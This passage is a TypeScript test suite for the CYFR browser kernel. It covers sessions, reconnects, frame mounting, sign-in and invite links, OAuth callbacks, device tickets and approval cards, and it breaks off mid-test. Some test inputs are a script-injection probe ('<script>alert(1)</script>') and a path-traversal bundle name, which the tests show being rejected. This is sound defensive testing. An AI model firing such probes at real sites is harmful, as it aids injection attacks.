// SPDX-License-Identifier: Apache-2.0
// Copyright 2026 CYFR Works Inc.

import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { test } from "node:test";

import { toBase64Url } from "../src/bytes.ts";
import { elsewhere } from "../src/confirm.ts";
import { Guard } from "../src/cards.ts";
import { type Browser, boot } from "../src/shell.ts";
import { BUILT, FakeClock, type FakeElement, FakeHome, FakeStore, type Json, OTHER, SESSION, fakeDocument, settle, until } from "./fakes.ts";
import { curve } from "./teller.ts";

const FRAME = "frm_01a09fee-045b-770b-b745-a62792bb8798";
const CARD = "card_01a09fee-045b-770b-b745-a62792bb8798";
const line = { card: CARD, revision: 1, kind: "line", state: "open", title: "Send your key?", facts: [], verdicts: ["deny", "allow_once"] };

/** The kernel document opened at `page` over a fake home: its body, and what it left for. */
async function document_(with_: { store?: FakeStore; page?: string; fragment?: string; query?: string; refuses?: boolean; pages?: string } = {}) {
  const document = fakeDocument();
  const home = new FakeHome();
  const clock = new FakeClock();
  const store = with_.store ?? new FakeStore();
  const left: string[] = [];
  const copied: string[] = [];
  /** Every post to a door of the home's, as it was sent. */
  const posts: [path: string, type: string, body: string][] = [];
  const doors = () => posts.filter(([path]) => path === "/auth/sign-in").map(([, , body]) => JSON.parse(body));
  let arrivals = 0;
  /** Who hears how the screen looks. */
  const looks: Parameters<Browser["looks"]>[0][] = [];
  const { page = "/" } = with_;
  /** What the address bar shows, and what it showed at each post, with what the tab kept by then. */
  let address = `${page}${with_.query ? `?${with_.query}` : ""}${with_.fragment ? `#${with_.fragment}` : ""}`;
  const shown: [address: string, kept: string[]][] = [];
  const layer = await boot({
    dial: home.dial,
    clock,
    store,
    pages: with_.pages ?? "https://accounts.example",
    leave: (url) => void left.push(url),
    fragment: () => {
      const read = address.split("#")[1] ?? "";
      if (read) address = page;
      return read;
    },
    looks: (hears) => void looks.push(hears),
    query: () => {
      const read = new URL(address, "https://home.example").searchParams;
      address = "/";
      return read;
    },
    page,
    post: async (path, type, body) => (posts.push([path, type, body]), shown.push([address, [...store.held.values()]]), { ok: !with_.refuses, json: async () => ({ request: "cmVxdWVzdA" }) }),
    arrived: () => void arrivals++,
    guard: new Guard(() => clock.now),
    copy: async (text) => void copied.push(text),
    save() {},
  });
  const [header, stage, form, system] = document.body.elements as [FakeElement, FakeElement, FakeElement, FakeElement];
  const [, status, signIn, own] = header.elements as [FakeElement, FakeElement, FakeElement, FakeElement];
  const frames = () => stage.elements.map((frame) => [frame.getAttribute("class"), frame.getAttribute("src")]);
  /** The socket's number for the stream `stream` on the newest socket. */
  const reading = (stream: string) => home.sent.find((frame) => frame.t === "sub" && frame.stream === stream)?.id as number;
  /** Ends the session, and with it every port the kernel holds. */
  const end = () => home.say({ t: "revoke", reason: "done" });
  /** The page of every frame the kernel ever made, mounted or not: what it would have fetched. */
  const fetched = () => document.made.filter(({ tagName }) => tagName === "iframe").map((frame) => frame.getAttribute("src"));
  return { home, clock, store, left, copied, header, doors, posts, shown, address: () => address, layer, arrivals: () => arrivals, stage, form, system, status, signIn, own, frames, fetched, reading, end, looks };
}

/** Opens Weather Lookup as the application would, and loads its page. */
async function openFrame(kernel: Awaited<ReturnType<typeof document_>>): Promise<MessagePort> {
  const app = kernel.stage.elements[0] as FakeElement;
  app.dispatch("load");
  const port = app.posted[0]?.ports[0] as MessagePort;
  port.postMessage({ t: "open_frame", id: 1, entry: "t:local.weather-lookup", binding: "tincture" });
  await until(() => kernel.home.sent.at(-1)?.op === "frame.open");
  const asked = kernel.home.sent.at(-1) as Json;
  kernel.home.say({ t: "ret", id: asked.id, ok: { opened: { frame: FRAME, entry: "t:local.weather-lookup:0.5.0", path: `/_t/${FRAME}/index.html`, title: "Weather Lookup" } } });
  await until(() => kernel.stage.elements.length === 2);
  return port;
}

test("a session's kernel reads its cards and mounts the application the home names", async () => {
  const kernel = await document_();
  assert.deepEqual(kernel.frames(), []);
  kernel.home.greet("app1");
  assert.deepEqual(kernel.home.sent.slice(1), [{ t: "sub", id: 1, stream: "system.cards", args: {} }]);
  assert.deepEqual(kernel.frames(), [["app", "/_app/app1/index.html"]]);
  assert.equal(kernel.signIn.hidden, true);
  // A bundle named as no bundle is not loaded.
  kernel.home.say({ t: "ready", activation: "act_1", ...BUILT, session_id: SESSION, session_expires: 1, app: "../../login" });
  assert.deepEqual(kernel.frames(), [["app", "/_app/app1/index.html"]]);
  kernel.end();
});

/** What a home of another catalog says first. */
const another = { t: "ready", activation: "act_1", ...BUILT, catalog: `sha256:${"0".repeat(64)}`, session_id: SESSION, session_expires: 1790000000000, app: "app1" };

test("a home of another catalog is opened anew once, and asked for nothing", async () => {
  const kernel = await document_();
  kernel.home.last.heard.open();
  kernel.home.say(another);
  assert.deepEqual([kernel.left, kernel.home.last.closed], [["/"], true]);
  assert.deepEqual([kernel.frames(), kernel.home.sent.map(({ t }) => t)], [[], ["hello"]]);
  kernel.end();
});

test("a page that opening anew did not change says which is the older of it and its home, and neither where that cannot be told", async () => {
  const kernel = await document_();
  kernel.home.last.heard.open();
  kernel.home.say(another);
  kernel.end();
  const [homes, pages, neither] = ["Your CYFR is older than this page. Update it.", "This page is older than your CYFR. Reload it.", "This page and your CYFR do not match. Reload it."];
  const says = async (page: string, release: unknown, said: string | undefined) => {
    (globalThis as { CYFR_RELEASE?: string }).CYFR_RELEASE = page;
    // In the same tab, which was left for this page once already.
    const again = await document_({ store: kernel.store });
    again.home.last.heard.open();
    again.home.say({ ...another, release });
    assert.deepEqual([again.left, again.home.last.closed], [[], true]);
    assert.equal(again.status.textContent, said, `${page} hears ${JSON.stringify(release)?.slice(0, 200)}`);
    again.end();
  };
  try {
    for (const before of ["1.9.9", "2.0.0-0", "2.0.0-alpha.12", "2.0.0-zz", "2.0.0-zzz", "2.0.0-zz.1"]) await says("2.0.0", before, homes);
    for (const after of ["2.0.1", "2.0.1-zz", "2.10.0", "10.0.0"]) await says("2.0.0", after, pages);
    // What a release is and how two order is the release's own rule, which has one list for all who hold it.
    const versions = (
      JSON.parse(readFileSync(new URL("../../../../tests/fixtures/release_manifest.json", import.meta.url), "utf8")) as {
        versions: { ascending: string[]; refused: string[] };
      }
    ).versions;
    for (const [at, release] of versions.ascending.entries()) {
      await says(release, release, neither);
      const next = versions.ascending[at + 1];
      if (next) await says(next, release, homes), await says(release, next, pages);
    }
    // A longer number is a greater one, whatever it begins with and however long both are.
    const [nines, more] = ["9".repeat(99), `1${"0".repeat(99)}`];
    for (const number of [(digits: string) => `${digits}.0.0`, (digits: string) => `2.0.${digits}`, (digits: string) => `2.0.0-${digits}`, (digits: string) => `2.0.0-rc.${digits}`]) {
      for (const [less, greater] of [["9", "10"], ["999999999", "1000000000"], [nines, more]] as const) await says(number(greater), number(less), homes), await says(number(less), number(greater), pages);
    }
    // One that names no release, or none that can be read, is not said to be the older, and neither is the page: what only turns into a version is none, and neither is one that has no end.
    const long = ["9".repeat(65_535), "1".repeat(65_536)].map((digits) => `2.0.0-${digits}`);
    const turns: unknown[] = [["1.0.0"], [["3.0.0"]], { toString: null }, { toString: "1.0.0" }, { length: 5 }];
    for (const unread of [undefined, null, 2, true, {}, ...turns, ...long, `1.0.0-a${".a".repeat(4_000_000)}`, "2.0.0-01", "02.0.0", ...versions.refused]) await says("2.0.0", unread, neither), await says("dev", unread, neither);
    await says("dev", "2.0.0", neither);
  } finally {
    (globalThis as { CYFR_RELEASE?: string }).CYFR_RELEASE = BUILT.release;
  }
});

test("a page whose tab's storage cannot be read opens all the same", async () => {
  const store = new FakeStore();
  store.getItem = () => {
    throw new DOMException("The operation is insecure.", "SecurityError");
  };
  const kernel = await document_({ store });
  kernel.home.greet("app1");
  assert.deepEqual([kernel.signIn.hidden, kernel.frames()], [true, [["app", "/_app/app1/index.html"]]]);
  kernel.end();
});

test("a home that runs anew is read from its start, and while it is away nobody is signed out of it", async () => {
  const kernel = await document_();
  kernel.home.greet("app1", "act_1");
  const [, signOut] = kernel.own.elements as [FakeElement, FakeElement & { disabled: boolean }];
  kernel.home.say({ t: "ev", id: kernel.reading("system.cards"), seq: 9, data: line });
  assert.equal(kernel.system.open, true);
  kernel.home.last.heard.close();
  assert.equal(signOut.disabled, true);
  kernel.clock.advance(250);
  kernel.home.last.heard.open();
  assert.equal(signOut.disabled, true);
  kernel.home.greet("app1", "act_2");
  assert.equal(signOut.disabled, false);
  // No cursor of the last run, and no card of it either: the home says what waits now.
  const reads = kernel.home.sent.filter(({ t }) => t === "sub");
  assert.deepEqual(reads.map(({ stream, cursor }) => [stream, cursor]), [["system.cards", undefined]]);
  assert.equal(kernel.system.open, false);
  kernel.home.say({ t: "ev", id: kernel.reading("system.cards"), seq: 1, data: line });
  assert.equal(kernel.system.open, true);
  kernel.end();
});

test("a revoke leaves no frame mounted: sign-in stands alone", async () => {
  const kernel = await document_();
  kernel.home.greet("app1");
  await openFrame(kernel);
  kernel.home.say({ t: "ev", id: kernel.reading("system.cards"), seq: 1, data: line });
  assert.equal(kernel.system.open, true);
  assert.equal(kernel.frames().length, 2);

  kernel.home.say({ t: "revoke", reason: "signed_out" });
  // The card closing tells the layer nothing is open, and that loads no application again.
  assert.deepEqual(kernel.frames(), []);
  assert.deepEqual([kernel.system.open, kernel.form.open, kernel.signIn.hidden], [false, false, false]);
  assert.equal(kernel.status.textContent, "Sign in to open your CYFR.");
  kernel.clock.advance(60_000);
  await settle();
  assert.deepEqual(kernel.frames(), []);
  assert.equal(kernel.home.sockets.length, 1);

  // With no session at all, the same.
  const fresh = await document_();
  fresh.home.last.heard.open();
  fresh.home.say({ t: "revoke", reason: "no_session" });
  assert.deepEqual([fresh.frames(), fresh.signIn.hidden], [[], false]);
  fresh.signIn.click();
  await settle();
  assert.deepEqual([fresh.posts, fresh.left], [[["/auth/sign-in", "application/json", "{}"]], ["https://accounts.example/account/sign#cmVxdWVzdA"]]);
});

test("an open frame outlasts a reconnect of the same activation, and ends with another", async () => {
  const kernel = await document_();
  kernel.home.greet("app1");
  const app = await openFrame(kernel);
  const told: Json[] = [];
  app.onmessage = (event) => void told.push(event.data);
  const frame = kernel.stage.elements[1] as FakeElement;
  frame.dispatch("load");
  const port = frame.posted[0]?.ports[0] as MessagePort;
  const heard: Json[] = [];
  port.onmessage = (event) => void heard.push(event.data);
  port.postMessage({ t: "invoke", id: 1, ref: "r:local.http:2.0.4", fn: "api#fetch", args: {} });
  await settle();

  // The socket drops: the call's answer is lost and said so, and the frame stays.
  kernel.home.last.heard.close();
  await settle();
  assert.deepEqual(heard.map(({ id, refusal }) => [id, refusal.class]), [[1, "uncertain"]]);
  assert.equal(kernel.status.textContent, "Reconnecting…");
  kernel.clock.advance(250);
  kernel.home.greet("app1", "act_1");
  assert.equal(kernel.frames().length, 2);
  port.postMessage({ t: "invoke", id: 2, ref: "r:local.http:2.0.4", fn: "api#fetch", args: {} });
  await settle();
  assert.deepEqual(kernel.home.sent.at(-1), { t: "frame", frame_id: FRAME, msg: { t: "invoke", id: 2, ref: "r:local.http:2.0.4", fn: "api#fetch", args: {} } });
  kernel.home.say({ t: "frame", frame_id: FRAME, msg: { t: "result", id: 2, ok: 7 } });
  await settle();
  assert.deepEqual(heard.at(-1), { t: "result", id: 2, ok: 7 });

  // The home ran anew: its frames' rows are gone, so the frame is closed and the application told.
  kernel.home.last.heard.close();
  kernel.clock.advance(500);
  kernel.home.greet("app1", "act_2");
  await settle();
  assert.deepEqual(kernel.frames(), [["app", "/_app/app1/index.html"]]);
  assert.deepEqual(told.at(-1), { t: "frame_verb", frame_id: FRAME, verb: "close", args: {} });
  assert.equal(kernel.home.sent.some(({ t, frame_id }) => t === "frame" && frame_id === FRAME), false);
  kernel.end();
});

const LIGHT = { mode: "light", accent: "#1f5fd1", locale: "en-GB", time_zone: "Europe/Lisbon", safe_areas: { top: 0, right: 0, bottom: 0, left: 0 } } as const;

test("the accent a canvas is told is the one the kernel's own page is drawn in, spelled as the tincture wire takes one", () => {
  const read = (path: string) => readFileSync(new URL(path, import.meta.url), "utf8");
  const [, light, dark] = read("../src/kernel.css").match(/--accent: light-dark\((\S+), (\S+)\);/) ?? [];
  assert.ok(light && dark);
  for (const accent of [light, dark]) assert.match(accent, /^#[0-9a-f]{6}$/);
  assert.ok(read("../src/main.ts").includes(`accent: dark.matches ? "${dark}" : "${light}"`));
  assert.deepEqual([light, dark], [LIGHT.accent, "#8db3ff"]);
});

test("a canvas is told how this screen looks with its port and as it turns, which the home is never asked or told", async () => {
  const kernel = await document_();
  kernel.looks[0]?.(LIGHT);
  kernel.home.greet("app1");
  const app = kernel.stage.elements[0] as FakeElement;
  app.dispatch("load");
  const port = app.posted[0]?.ports[0] as MessagePort;
  const heard: Json[][] = [];
  const shown: Json[] = [];
  const canvas = { prefs: { revision: 3, document: { rows: 2 } }, person: { name: "Ada" } };
  for (const [at, held] of [canvas, undefined].entries()) {
    port.postMessage({ t: "open_frame", id: at + 1, entry: "t:local.canvas", binding: "tincture" });
    await settle();
    const asked = kernel.home.sent.findLast(({ op }) => op === "frame.open") as Json;
    const id = FRAME.replace("8798", `879${at}`);
    kernel.home.say({ t: "ret", id: asked.id, ok: { opened: { frame: id, entry: "t:local.canvas:0.5.0", path: `/_t/${id}/index.html`, title: "Canvas", canvas: held } } });
    await settle();
    const frame = kernel.stage.elements[at + 1] as FakeElement;
    frame.dispatch("load");
    shown.push((frame.posted[0]?.data as Json).canvas);
    const said: Json[] = (heard[at] = []);
    (frame.posted[0]?.ports[0] as MessagePort).onmessage = (event) => void said.push(event.data);
  }
  assert.deepEqual(shown, [{ ...canvas, appearance: LIGHT }, null]);

  // The screen turns dark: the canvas alone hears it, and keeps what else it was told.
  const [dark, before] = [{ ...LIGHT, mode: "dark", accent: "#8db3ff" } as const, kernel.home.sent.length];
  kernel.looks[0]?.(dark);
  await settle();
  const told = heard.map((said) => said.filter(({ on }) => on === "canvas"));
  assert.deepEqual(told, [[{ t: "told", on: "canvas", value: { appearance: dark } }], []]);
  assert.equal(kernel.home.sent.length, before);
  kernel.end();
});

test("back from the account's pages, only the tab that asked settles the card and makes the call", async () => {
  // The originating tab: it holds the call, and left to sign its card.
  const store = new FakeStore();
  store.setItem("cyfr.waiting", JSON.stringify({ [CARD]: { op: "vault.put", args: { entry: "e", name: "OpenAI", kind: "api_key" }, idem: "k1" } }));
  store.setItem("cyfr.handoff", JSON.stringify({ kind: "confirm", card: CARD, revision: 2 }));
  const origin = await document_({ store, fragment: "c2lnbmVk" });
  origin.home.greet();
  await settle();
  const settled = origin.home.sent.at(-1) as Json;
  assert.deepEqual([settled.op, settled.args], ["system.settle", { card: CARD, revision: 2, verdict: "sign", signed: "c2lnbmVk" }]);
  origin.home.say({ t: "ret", id: settled.id, ok: {} });
  await settle();
  const again = origin.home.sent.at(-1) as Json;
  assert.deepEqual([again.op, again.idem, again.confirmation], ["vault.put", "k1", CARD]);
  origin.home.say({ t: "ret", id: again.id, ok: { stored: { entry: "e", revision: 1 } } });
  await settle();
  assert.equal(origin.form.querySelectorAll("h2")[0]?.textContent, "Stored");

  // A tab handed the same return without the call: nothing is settled, and it says why.
  const other = new FakeStore();
  other.setItem("cyfr.handoff", JSON.stringify({ kind: "confirm", card: CARD, revision: 2 }));
  const stranger = await document_({ store: other, fragment: "c2lnbmVk" });
  stranger.home.greet();
  await settle();
  assert.equal(stranger.home.sent.some(({ t }) => t === "call"), false);
  assert.deepEqual(stranger.form.querySelectorAll("p").map((said) => said.textContent)[0], elsewhere().message);

  // A fragment that no hand-off of this tab waits for is not read as a signature.
  const plain = await document_({ fragment: "c2lnbmVk" });
  plain.home.greet();
  await settle();
  assert.deepEqual([plain.posts, plain.home.sent.some(({ t }) => t === "call")], [[], false]);
  for (const kernel of [origin, stranger, plain]) kernel.end();
});

test("a sign-in's return is exchanged at the door before the socket opens", async () => {
  const store = new FakeStore();
  store.setItem("cyfr.handoff", JSON.stringify({ kind: "sign_in" }));
  const kernel = await document_({ store, fragment: "c2lnbmVk" });
  assert.deepEqual(kernel.doors(), [{ signed: "c2lnbmVk" }]);
  assert.equal(store.getItem("cyfr.handoff"), null);
  assert.equal(kernel.home.sockets.length, 1);

  // Only a session makes the page's address the home's own: with none, it stays where sign-in returns to.
  kernel.home.last.heard.open();
  kernel.home.say({ t: "revoke", reason: "no_session" });
  assert.equal(kernel.arrivals(), 0);
  kernel.signIn.click();
  await settle();
  const signedIn = await document_({ store, fragment: "c2lnbmVk" });
  signedIn.home.greet();
  assert.equal(signedIn.arrivals(), 1);
  signedIn.end();
});

/** What a home's own links hold: the token it is set up by, and an invitation's code. */
const links = [
  { page: "/setup", door: "/auth/setup", word: "a1".repeat(32), name: "token", says: "Set up this CYFR" },
  { page: "/invite", door: "/auth/invite", word: Buffer.alloc(32, 7).toString("base64url"), name: "code", says: "Join this CYFR" },
] as const;

test("a link that sets up a home or invites to it is signed for, and its word goes to its own door, once", async () => {
  for (const { page, door, word, name, says } of links) {
    // The tab had left to sign in, and kept something of whoever was here before.
    const store = new FakeStore();
    store.setItem("cyfr.handoff", JSON.stringify({ kind: "sign_in" }));
    store.setItem("cyfr.waiting", JSON.stringify({ [CARD]: { op: "vault.put", args: { entry: "e" }, idem: "k1" } }));
    const kernel = await document_({ store, page, fragment: word });
    assert.deepEqual([kernel.address(), kernel.posts, [...store.held]], [page, [], []]);
    assert.deepEqual([kernel.signIn.textContent, kernel.signIn.hidden, kernel.status.textContent, kernel.home.sockets.length], [says, false, "", 0]);

    // Pressed, it asks its own door, and the tab keeps what it left with.
    kernel.signIn.click();
    await settle();
    assert.deepEqual(kernel.posts, [[door, "application/json", "{}"]]);
    assert.deepEqual(kernel.left, ["https://accounts.example/account/sign#cmVxdWVzdA"]);
    assert.deepEqual([...store.held], [["cyfr.handoff", JSON.stringify({ kind: page.slice(1), [name]: word })]]);

    // Back, the word and what was signed are handed over together, and neither is kept.
    const back = await document_({ store, page: "/login", fragment: "c2lnbmVk" });
    assert.deepEqual(back.posts, [[door, "application/json", JSON.stringify({ signed: "c2lnbmVk", [name]: word })]]);
    assert.deepEqual([[...store.held], back.address(), back.home.sockets.length, back.signIn.textContent], [[], "/login", 1, "Sign in"]);
    back.home.greet();
    assert.deepEqual([back.arrivals(), back.signIn.hidden, back.frames()], [1, true, [["app", "/_app/app1/index.html"]]]);
    back.end();
  }
});

test("a word is gone from the tab before its door hears it, and one that is refused is not handed over again", async () => {
  for (const { page, door, word, name } of links) {
    const store = new FakeStore();
    store.setItem("cyfr.handoff", JSON.stringify({ kind: page.slice(1), [name]: word }));
    const kernel = await document_({ store, page: "/login", fragment: "c2lnbmVk", refuses: true });
    assert.deepEqual([kernel.posts.map(([path]) => path), kernel.shown], [[door], [["/login", []]]]);
    // Its person is at sign-in, and no older session is opened in place of the one that was asked for.
    assert.deepEqual([kernel.home.sockets.length, kernel.signIn.hidden, kernel.signIn.textContent, kernel.status.textContent, kernel.frames()], [0, false, "Sign in", "This link was not accepted.", []]);
    const again = await document_({ store, page: "/login" });
    assert.deepEqual([again.posts, [...store.held]], [[], []]);
    again.end();

    // A door that gives nothing to sign says so, and nothing is left for.
    const closed = await document_({ store, page, fragment: word, refuses: true });
    closed.signIn.click();
    await settle();
    assert.deepEqual([closed.left, [...store.held], closed.status.textContent], [[], [], "This link was not accepted."]);
  }
});

test("a link whose word is none opens nothing, and the page is as it ever is", async () => {
  const [setup, invite] = links.map(({ word }) => word) as [string, string];
  const none = {
    "/setup": ["", setup.slice(1), `${setup}a`, setup.toUpperCase(), `${setup.slice(1)}g`, invite, "<b>".padEnd(64, "a")],
    "/invite": ["", invite.slice(1), `${invite}A`, `${invite.slice(1)}=`, `${invite.slice(1)}+`, setup],
    "/": [setup, invite],
    "/login": [setup, invite],
  };
  for (const [page, words] of Object.entries(none)) {
    for (const fragment of words) {
      const link = page in { "/setup": 0, "/invite": 0 };
      const store = new FakeStore();
      store.setItem("cyfr.waiting", "{}");
      const kernel = await document_({ store, page, fragment });
      assert.deepEqual([kernel.posts, kernel.left, kernel.home.sockets.length, [...store.held.keys()]], [[], [], 1, ["cyfr.waiting"]], page + fragment);
      if (link) assert.equal(kernel.address(), page);
      // With no session it stands at sign-in, and says why the link did nothing.
      kernel.home.last.heard.open();
      kernel.home.say({ t: "revoke", reason: "no_session" });
      assert.deepEqual([kernel.status.textContent, kernel.signIn.hidden, kernel.signIn.textContent], [link ? "This link opens nothing." : "Sign in to open your CYFR.", false, "Sign in"], page + fragment);
      kernel.signIn.click();
      await settle();
      assert.deepEqual(kernel.posts.map(([path]) => path), ["/auth/sign-in"]);

      // With one it opens, and says so once.
      const open = await document_({ page, fragment });
      open.home.greet();
      assert.deepEqual([open.status.textContent, open.signIn.hidden, open.frames().length], [link ? "This link opens nothing." : "", true, 1]);
      open.home.last.heard.close();
      open.clock.advance(250);
      open.home.greet();
      assert.equal(open.status.textContent, "");
      open.end();
    }
  }
});

test("a home that names no accounts has nothing to press, whatever link opens it", async () => {
  for (const { page, word } of links) {
    const kernel = await document_({ page, fragment: word, pages: "" });
    assert.deepEqual([kernel.signIn.hidden, kernel.status.textContent, kernel.posts], [true, "This CYFR names no accounts to sign in with.", []]);
  }
});

test("what another service answers is handed to the home once, and is in no address, store or frame", async () => {
  const page = "/auth/oauth/callback";
  const query = "state=st%2Bte&code=c0%2Fde&scope=email";
  // A hand-off this tab never came back from is not taken for this return, whatever fragment a service adds.
  const store = new FakeStore();
  store.setItem("cyfr.handoff", JSON.stringify({ kind: "sign_in" }));
  const kernel = await document_({ store, page, query, fragment: "_=_" });
  assert.deepEqual(kernel.posts, [[page, "application/json", JSON.stringify({ state: "st+te", code: "c0/de" })]]);
  // The address was the home's own before anything was posted.
  assert.deepEqual([kernel.shown, kernel.address(), kernel.home.sockets.length], [[["/", []]], "/", 1]);
  kernel.home.greet();
  const app = kernel.stage.elements[0] as FakeElement;
  app.dispatch("load");
  await settle();
  assert.deepEqual([kernel.status.textContent, kernel.frames()], ["", [["app", "/_app/app1/index.html"]]]);
  const everywhere = JSON.stringify([[...store.held], kernel.home.sockets.map(({ texts }) => texts), app.posted.map(({ data }) => data), kernel.fetched()]);
  for (const word of ["st+te", "c0/de", "st%2Bte", "c0%2Fde"]) assert.equal(everywhere.includes(word), false, word);
  kernel.end();

  // One that holds no answer posts nothing, and one the home refuses is not posted again: either way it says so.
  for (const [asked, refuses] of [["error=access_denied&state=s", false], ["code=c", false], ["state=&code=c", false], ["state=s&code=", false], ["", false], [query, true]] as const) {
    const failed = await document_({ page, query: asked, refuses });
    assert.deepEqual([failed.posts.length, failed.address(), failed.home.sockets.length], [refuses ? 1 : 0, "/", 1], asked);
    failed.home.greet();
    assert.deepEqual([failed.status.textContent, failed.frames().length], ["That account was not connected.", 1], asked);
    failed.end();
  }
});

test("another session's ready drops all that the last one showed, and shows what is the new one's", async () => {
  const store = new FakeStore();
  const kernel = await document_({ store });
  kernel.home.greet("app1");
  const app = await openFrame(kernel);
  app.postMessage({ t: "host", id: 2, act: "share_form" });
  app.postMessage({ t: "op", id: 3, op: "message.send", args: { body: "hi" }, idem: "k1" });
  await settle();
  store.setItem("cyfr.waiting", JSON.stringify({ [CARD]: { op: "vault.put", args: { entry: "e" }, idem: "k1" } }));
  kernel.home.say({ t: "ev", id: kernel.reading("system.cards"), seq: 1, data: line });
  assert.deepEqual([kernel.frames().length, kernel.form.open, kernel.system.open], [2, true, true]);

  // The same opening of the home, the same application, and another person's session.
  kernel.home.last.heard.close();
  kernel.clock.advance(250);
  kernel.home.greet("app1", "act_1", OTHER);
  await settle();
  assert.deepEqual([kernel.form.open, kernel.system.open, [...store.held]], [false, false, []]);
  assert.deepEqual([kernel.signIn.hidden, kernel.status.textContent, kernel.frames()], [true, "", [["app", "/_app/app1/index.html"]]]);
  // It is a frame of its own, and not the last session's, and the home hears of nothing but the cards.
  assert.equal(kernel.fetched().filter((page) => page === "/_app/app1/index.html").length, 2);
  assert.deepEqual(kernel.home.sent.slice(1).map(({ t, stream, cursor }) => [t, stream, cursor]), [["sub", "system.cards", undefined]]);
  // Its cards are read, and are the only ones there are.
  kernel.home.say({ t: "ev", id: kernel.reading("system.cards"), seq: 1, data: { ...line, title: "Another?" } });
  assert.deepEqual([kernel.system.open, kernel.system.querySelectorAll("h2")[0]?.textContent], [true, "Another?"]);
  kernel.end();
  app.close();
});

test("a device's ticket is posted alone, once, before the socket opens, and only where a device sends its browser", async () => {
  const unlock = JSON.parse(readFileSync(new URL("../../../../tests/fixtures/device_unlock.json", import.meta.url), "utf8")).exchange;
  const { get, post, fragment, form } = unlock.http.unlock_complete;
  assert.deepEqual([get, post, fragment, unlock.units.ticket], ["/auth/device/complete", "/auth/device/complete", "ticket", "base64url_unpadded"]);
  const ticket = Buffer.alloc(unlock.ticket_bytes, 7).toString("base64url");

  // What is posted is the vector's form but for the token of a page a home wrote: the door is held by its `Origin`.
  const kernel = await document_({ page: "/auth/device/complete", fragment: ticket });
  assert.deepEqual(kernel.posts, [[post, "application/x-www-form-urlencoded", `ticket=${ticket}`]]);
  assert.deepEqual([...new URLSearchParams(kernel.posts[0]?.[2]).keys()], form.filter((field: string) => field !== "_csrf_token"));
  assert.equal(kernel.home.sockets.length, 1);
  assert.equal(JSON.stringify([...kernel.store.held]).includes(ticket), false);
  kernel.home.greet();
  assert.equal(kernel.arrivals(), 1);
  kernel.end();

  // A ticket anywhere else is not read.
  assert.deepEqual((await document_({ fragment: ticket })).posts, []);
});

test("a ticket goes to its own door whatever the tab had left for, and one that is none or refused opens no session", async () => {
  const ticket = Buffer.alloc(32, 7).toString("base64url");
  // The tab had left to sign in, or to sign a card, and never came back from it: the ticket is no answer to either.
  for (const handoff of [{ kind: "sign_in" }, { kind: "confirm", card: CARD, revision: 2 }]) {
    const store = new FakeStore();
    store.setItem("cyfr.waiting", JSON.stringify({ [CARD]: { op: "vault.put", args: { entry: "e" }, idem: "k1" } }));
    store.setItem("cyfr.handoff", JSON.stringify(handoff));
    const kernel = await document_({ store, page: "/auth/device/complete", fragment: ticket });
    assert.deepEqual(kernel.posts, [["/auth/device/complete", "application/x-www-form-urlencoded", `ticket=${ticket}`]], handoff.kind);
    // Nothing the tab kept of whoever was here before is there for whoever the ticket lets in.
    assert.deepEqual([...store.held], []);
    kernel.home.greet();
    await settle();
    assert.equal(kernel.home.sent.some(({ t }) => t === "call"), false, handoff.kind);
    kernel.end();
  }

  // What is no ticket is not posted, and what the home refuses is not unlocked: either way no socket is opened,
  // so a session an older cookie still holds is not taken for the one that was asked for.
  const none = ["", `${ticket}A`, ticket.slice(1), `${ticket.slice(1)}=`, "<script>alert(1)</script>".padEnd(43, "x"), `${ticket.slice(0, 42)}+`];
  for (const [fragment, refuses] of [...none.map((fragment) => [fragment, false] as const), [ticket, true] as const]) {
    const kernel = await document_({ page: "/auth/device/complete", fragment, refuses });
    assert.equal(kernel.posts.length, refuses ? 1 : 0, fragment);
    assert.deepEqual([kernel.status.textContent, kernel.home.sockets.length, kernel.signIn.hidden, kernel.frames()], ["Not unlocked", 0, false, []], fragment);
  }
});

test("the application opens no form over a card, and what the kernel says over one is put beneath it, its guard begun anew", async () => {
  // Back from signing: the kernel says what was stored, and a card waits too.
  const store = new FakeStore();
  store.setItem("cyfr.waiting", JSON.stringify({ [CARD]: { op: "vault.put", args: { entry: "e", name: "OpenAI", kind: "api_key" }, idem: "k1" } }));
  store.setItem("cyfr.handoff", JSON.stringify({ kind: "confirm", card: CARD, revision: 2 }));
  const kernel = await document_({ store, fragment: "c2lnbmVk" });
  kernel.home.greet("app1");
  const app = kernel.stage.elements[0] as FakeElement;
  app.dispatch("load");
  const port = app.posted[0]?.ports[0] as MessagePort;
  const told: Json[] = [];
  port.onmessage = (event) => void told.push(event.data);
  const approve = () => kernel.system.querySelectorAll("button").find((made) => made.textContent === "Allow once")?.click();
  const verdicts = () => kernel.home.sent.filter(({ op, args }) => op === "system.settle" && args.verdict !== "sign").length;
  kernel.home.say({ t: "ev", id: kernel.reading("system.cards"), seq: 1, data: { ...line, card: CARD.replace("8798", "8799") } });
  kernel.clock.advance(400);

  // The notice opens after the card, and so over it: the card is shown again on top, and is not answered where the notice was.
  for (const op of ["system.settle", "vault.put"]) {
    await settle();
    assert.equal(kernel.home.sent.at(-1)?.op, op);
    kernel.home.say({ t: "ret", id: kernel.home.sent.at(-1)?.id, ok: { stored: { entry: "e", revision: 1 } } });
  }
  await settle();
  assert.deepEqual([kernel.form.querySelectorAll("h2")[0]?.textContent, kernel.system.shows], ["Stored", 2]);
  approve();
  kernel.clock.advance(399);
  approve();
  assert.equal(verdicts(), 0, "an approving click right after the card was uncovered is not taken");

  // While the card waits, the application's forms are refused: nothing of a lower ring's asking covers it.
  for (const [id, act] of ["secret_form", "pair_form", "share_form"].entries()) port.postMessage({ t: "host", id, act });
  await settle();
  assert.deepEqual(told.filter(({ refusal }) => refusal).map(({ id, refusal }) => [id, refusal.reason]), [[0, "card_open"], [1, "card_open"], [2, "card_open"]]);
  assert.deepEqual([kernel.form.querySelectorAll("h2")[0]?.textContent, kernel.form.shows], ["Stored", 1]);
  kernel.clock.advance(1);
  approve();
  assert.equal(verdicts(), 1);
  kernel.end();
  port.close();
});

test("a revoke with a card open and a newer application waiting never makes a frame, at any point", async () => {
  const kernel = await document_();
  kernel.home.greet("app1");
  kernel.home.say({ t: "ev", id: kernel.reading("system.cards"), seq: 1, data: line });
  // A newer bundle is named while the card is open: it waits for the card to close.
  kernel.home.last.heard.close();
  kernel.clock.advance(250);
  kernel.home.greet("app2");
  assert.deepEqual(kernel.fetched(), ["/_app/app1/index.html"]);
  assert.equal(kernel.system.open, true);

  // The revoke ends the card stream, which closes the card, which is when the waiting bundle would load.
